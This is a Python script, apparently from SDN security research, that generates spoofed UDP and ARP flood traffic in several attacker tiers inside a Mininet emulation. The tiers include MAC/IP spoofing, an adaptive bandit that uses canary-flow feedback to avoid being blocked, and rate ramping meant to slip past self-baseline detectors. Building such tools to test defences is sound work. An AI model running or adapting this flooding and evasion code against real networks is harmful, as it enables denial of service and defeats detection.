"""Attack generator for tiers T0-T4 (runs inside a Mininet host namespace; stays in the emulation).

  T0 naive spoofer      random MAC, IP, ports per packet; never sends ARP/DHCP
  T1 primed spoofer     one ARP per forged identity before use
  T2 compromised host   real MAC/IP, only ports and destinations vary
  T3 adaptive           epsilon-greedy search over (rate multiplier, pattern) using only
                        block/no-block feedback from a canary flow; base tier T1 or T2
  T4 mimicry            real MAC/IP (like T2); rate optionally ramped linearly from 0 to
                        --rate over --ramp-s seconds, so the instantaneous rate a self-
                        baseline detector sees climbs slowly rather than stepping -- the
                        same evasion sim_core.py's T4/ramp_s models, replicated here
                        against the real controller instead of the simulator.

Patterns: const | burst (1 s at 5x rate every 5 s, same mean) |
          periodic (LOFT-style: N flows re-sent just inside the idle timeout, same mean rate)
Fields:   all (identity and ports randomised) | ports (identity fixed, L4 ports randomised)
"""
import argparse
import json
import os
import random
import select
import socket
import threading
import time

from scapy.all import ARP, IP, UDP, Ether, Raw

CANARY_PORT = 9000


def rand_mac(rng):
    b = [0x02, rng.randrange(256), rng.randrange(256), rng.randrange(256), rng.randrange(256), rng.randrange(256)]
    return ":".join(f"{x:02x}" for x in b)


def rand_ip(rng):
    return f"10.{rng.randrange(1, 255)}.{rng.randrange(1, 255)}.{rng.randrange(1, 255)}"


class Gen:
    def __init__(self, a, rng, targets):
        self.a, self.rng, self.targets = a, rng, targets
        self.fixed = None
        tier = a.base_tier if a.tier == "T3" else a.tier
        self.tier = tier
        if tier in ("T2", "T4"):
            self.fixed = (a.mac, a.ip)
        elif a.fields == "ports":
            self.fixed = (rand_mac(rng), rand_ip(rng))
        self.primed = set()

    def identity(self):
        if self.fixed:
            return self.fixed
        return rand_mac(self.rng), rand_ip(self.rng)

    def packet(self):
        mac, ip = self.identity()
        t = self.rng.choice(self.targets)
        sport = self.rng.randrange(1024, 65535)
        dport = self.rng.randrange(1024, 65535)
        pre = None
        if self.tier == "T1" and mac not in self.primed:
            self.primed.add(mac)
            pre = bytes(Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, hwsrc=mac, psrc=ip, pdst=t["ip"]))
        pkt = bytes(Ether(src=mac, dst=t["mac"]) / IP(src=ip, dst=t["ip"]) / UDP(sport=sport, dport=dport) / Raw(b"A" * 32))
        return pre, pkt


def run_epoch(sock, gen, rate, pattern, seconds, idle, stats):
    """Send for `seconds` at mean `rate` PPS with the given pattern; return packets sent."""
    t0 = time.perf_counter()
    sent = 0
    if pattern == "periodic":
        n = max(1, int(rate * max(1.0, idle - 1.0)))
        pk = [gen.packet() for _ in range(n)]
        i = 0
        while True:
            t = t0 + i / rate
            if t - t0 > seconds:
                break
            d = t - time.perf_counter()
            if d > 0:
                time.sleep(d)
            pre, p = pk[i % n]
            if pre and i < n:
                sock.send(pre)
            sock.send(p)
            sent += 1
            i += 1
        return sent
    i = 0
    while True:
        if pattern == "burst":
            npb = max(1, int(5 * rate))              # packets per burst: 1 s at 5x rate, every 5 s
            k, within = divmod(i, npb)
            t = t0 + k * 5.0 + within / (5.0 * rate)
        else:
            t = t0 + i / rate
        if t - t0 > seconds:
            break
        d = t - time.perf_counter()
        if d > 0:
            time.sleep(d)
        pre, p = gen.packet()
        if pre:
            sock.send(pre)
        sock.send(p)
        sent += 1
        i += 1
    return sent


def run_epoch_ramp(sock, gen, rate, seconds, ramp_s, stats):
    """T4 const-pattern send loop whose instantaneous rate climbs linearly from 0 to
    `rate` over `ramp_s` seconds, then holds -- a coarse-time-step budget scheme
    matching sim_core.py's attacker_inst_rate() ramp model (0.1 s steps), rather
    than an exact analytic inter-arrival schedule."""
    dt = 0.1
    t0 = time.perf_counter()
    sent = 0
    budget = 0.0
    steps = int(seconds / dt)
    for i in range(steps):
        t_target = t0 + i * dt
        d = t_target - time.perf_counter()
        if d > 0:
            time.sleep(d)
        elapsed = i * dt
        inst_rate = rate if ramp_s <= 0 else rate * min(1.0, elapsed / ramp_s)
        budget += inst_rate * dt
        n = int(budget)
        budget -= n
        for _ in range(n):
            pre, p = gen.packet()
            if pre:
                sock.send(pre)
            sock.send(p)
            sent += 1
    return sent


def canary_loop(dst, stop, log):
    """Attacker's feedback channel: does a fresh flow from my real address still get through?"""
    while not stop.is_set():
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.bind(("", random.randint(20000, 60000)))
            s.sendto(b"c", (dst, CANARY_PORT))
            r, _, _ = select.select([s], [], [], 0.8)
            log.append((time.time(), bool(r)))
        finally:
            s.close()
        time.sleep(0.5)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--tier", default="T0")
    ap.add_argument("--base-tier", default="T1")
    ap.add_argument("--rate", type=float, default=20.0)
    ap.add_argument("--pattern", default="const")
    ap.add_argument("--fields", default="all")
    ap.add_argument("--duration", type=float, default=60.0)
    ap.add_argument("--seed", type=int, default=1)
    ap.add_argument("--iface", required=True)
    ap.add_argument("--mac", required=True)
    ap.add_argument("--ip", required=True)
    ap.add_argument("--targets", required=True)
    ap.add_argument("--idle", type=float, default=10.0)
    ap.add_argument("--epochs", type=int, default=6)
    ap.add_argument("--epoch-s", type=float, default=10.0)
    ap.add_argument("--canary-dst", default=None)
    ap.add_argument("--ramp-s", type=float, default=0.0)
    ap.add_argument("--out", required=True)
    a = ap.parse_args()
    rng = random.Random(a.seed)
    targets = json.load(open(a.targets))
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    sock.bind((a.iface, 0))
    gen = Gen(a, rng, targets)
    rec = {"tier": a.tier, "rate": a.rate, "pattern": a.pattern, "fields": a.fields,
           "ramp_s": a.ramp_s, "start": time.time(), "epochs": []}
    sent = 0
    if a.tier == "T4":
        sent = run_epoch_ramp(sock, gen, a.rate, a.duration, a.ramp_s, rec)
    elif a.tier != "T3":
        sent = run_epoch(sock, gen, a.rate, a.pattern, a.duration, a.idle, rec)
    else:
        stop = threading.Event()
        clog = []
        threading.Thread(target=canary_loop, args=(a.canary_dst, stop, clog), daemon=True).start()
        arms = [(m, p) for m in (0.25, 0.5, 1.0, 2.0) for p in ("const", "burst")]
        value = {k: 0.0 for k in arms}
        count = {k: 0 for k in arms}
        order = arms[:]
        rng.shuffle(order)
        for ep in range(a.epochs):
            if ep < len(order):
                arm = order[ep]
            elif rng.random() < 0.2:
                arm = rng.choice(arms)
            else:
                arm = max(arms, key=lambda k: value[k])
            t_a = time.time()
            n = run_epoch(sock, gen, a.rate * arm[0], arm[1], a.epoch_s, a.idle, rec)
            sent += n
            ok = [r for t, r in clog if t >= t_a]
            frac = (sum(ok) / len(ok)) if ok else 1.0
            reward = (n / a.epoch_s) * (1.0 if frac >= 0.5 else 0.0)
            count[arm] += 1
            value[arm] += (reward - value[arm]) / count[arm]
            rec["epochs"].append({"epoch": ep, "mult": arm[0], "pattern": arm[1], "pps": n / a.epoch_s,
                                  "canary_ok": frac, "reward": reward, "t0": t_a})
        stop.set()
    rec["end"] = time.time()
    rec["sent"] = sent
    json.dump(rec, open(a.out, "w"))


if __name__ == "__main__":
    main()
